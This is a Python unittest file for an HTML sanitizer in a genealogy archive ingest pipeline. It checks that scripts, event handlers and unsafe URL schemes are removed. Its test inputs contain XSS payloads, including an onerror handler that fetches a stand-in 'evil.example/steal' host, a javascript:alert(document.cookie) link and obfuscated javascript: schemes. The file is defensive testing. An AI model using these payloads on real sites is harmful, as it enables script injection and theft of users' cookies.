"""
Tests for archival clean_html allowlist sanitization (ingest layer).
"""
import importlib.util
import sqlite3
import tempfile
import unittest
from pathlib import Path

from pipeline.ingest.html_sanitizer import is_safe_url, sanitize_html


HAS_PRESERVE_DEPS = (
    importlib.util.find_spec("requests") is not None
    and importlib.util.find_spec("bs4") is not None
)


class TestSanitizeCleanHtml(unittest.TestCase):
    def test_fixture_record_neutralizes_script_onerror_and_javascript_link(self):
        raw_html = (
            '<div class="space-y-4">'
            '<p class="font-serif">1930 Census Entry: Augustus Wright</p>'
            '<script>alert("xss")</script>'
            '<img src="/assets/doc.jpg" onerror="fetch(\'https://evil.example/steal\')" alt="Census" />'
            '<a href="javascript:alert(document.cookie)" target="_blank" rel="noopener noreferrer">View Source</a>'
            '</div>'
        )
        sanitized = sanitize_html(raw_html)
        self.assertNotIn("<script", sanitized.lower())
        self.assertNotIn("alert(", sanitized)
        self.assertNotIn("onerror", sanitized.lower())
        self.assertNotIn("javascript:", sanitized.lower())
        self.assertIn("1930 Census Entry: Augustus Wright", sanitized)
        self.assertIn('<img src="/assets/doc.jpg" alt="Census" />', sanitized)
        self.assertIn('<a target="_blank" rel="noopener noreferrer">View Source</a>', sanitized)

    def test_strips_dangerous_elements_and_on_attributes(self):
        raw_html = (
            '<style>body { display: none; }</style>'
            '<iframe src="https://evil.example">fallback</iframe>'
            '<object data="https://evil.example/x.swf">obj</object>'
            '<embed src="https://evil.example/x.swf">'
            '<form action="https://evil.example/post"><input type="text"></form>'
            '<p onclick="evil()" onmouseover="evil2()" class="font-bold">Preserved text</p>'
        )
        sanitized = sanitize_html(raw_html)
        for forbidden in ("<style", "<iframe", "<object", "<embed", "<form", "<input", "onclick", "onmouseover", "fallback", "display: none"):
            self.assertNotIn(forbidden, sanitized.lower())
        self.assertEqual(sanitized, '<p class="font-bold">Preserved text</p>')

    def test_url_scheme_validation(self):
        self.assertTrue(is_safe_url("https://web.archive.org/web/2018/page.htm"))
        self.assertTrue(is_safe_url("http://example.com/a.htm"))
        self.assertTrue(is_safe_url("mailto:archivist@example.org"))
        self.assertTrue(is_safe_url("index3.htm#Allen"))
        self.assertTrue(is_safe_url("/assets/archive_media/photo.jpg"))
        self.assertFalse(is_safe_url("javascript:alert(1)"))
        self.assertFalse(is_safe_url("  JaVaScRiPt:alert(1)"))
        self.assertFalse(is_safe_url("java\tscript:alert(1)"))
        self.assertFalse(is_safe_url("data:text/html,<script>alert(1)</script>"))
        self.assertFalse(is_safe_url("vbscript:msgbox(1)"))

        obfuscated = '<a href="java&#x09;script:alert(1)">Link</a>'
        self.assertEqual(sanitize_html(obfuscated), "<a>Link</a>")

    def test_preserves_safe_archival_markup_and_rel_target(self):
        safe = (
            '<h2 class="text-2xl font-serif text-[#F3EBE3]">Bible Register</h2>'
            '<p class="border border-[#26221E] p-3">Recorded <span class="font-bold text-[#C68B59]">1878</span>.</p>'
            '<a href="https://example.org/record" target="_blank" rel="noopener noreferrer">Citation</a>'
        )
        self.assertEqual(sanitize_html(safe), safe)

    @unittest.skipUnless(HAS_PRESERVE_DEPS, "requests and beautifulsoup4 required for preserve_site integration test")
    def test_preserve_site_save_page_to_db_sanitizes_clean_html(self):
        from pipeline.ingest.preserve_site import GenealogyPreservationPipeline

        with tempfile.TemporaryDirectory() as tmpdir:
            pipeline = GenealogyPreservationPipeline(output_dir=tmpdir, db_name="test.db")
            pipeline.save_page_to_db({
                "filename": "fixture.htm",
                "title": "Fixture Record",
                "clean_html": '<p>Safe</p><script>evil()</script><img src="a.jpg" onerror="evil()"><a href="javascript:evil()">bad</a>',
                "text_content": "Safe",
                "wayback_url": "https://web.archive.org/web/2018/fixture.htm",
                "timestamp": "20180101000000",
            })
            conn = sqlite3.connect(str(Path(tmpdir) / "test.db"))
            row = conn.execute("SELECT clean_html FROM pages WHERE filename = ?", ("fixture.htm",)).fetchone()
            conn.close()
            self.assertIsNotNone(row)
            stored = row[0]
            self.assertNotIn("<script", stored.lower())
            self.assertNotIn("onerror", stored.lower())
            self.assertNotIn("javascript:", stored.lower())
            self.assertIn("<p>Safe</p>", stored)


if __name__ == "__main__":
    unittest.main()
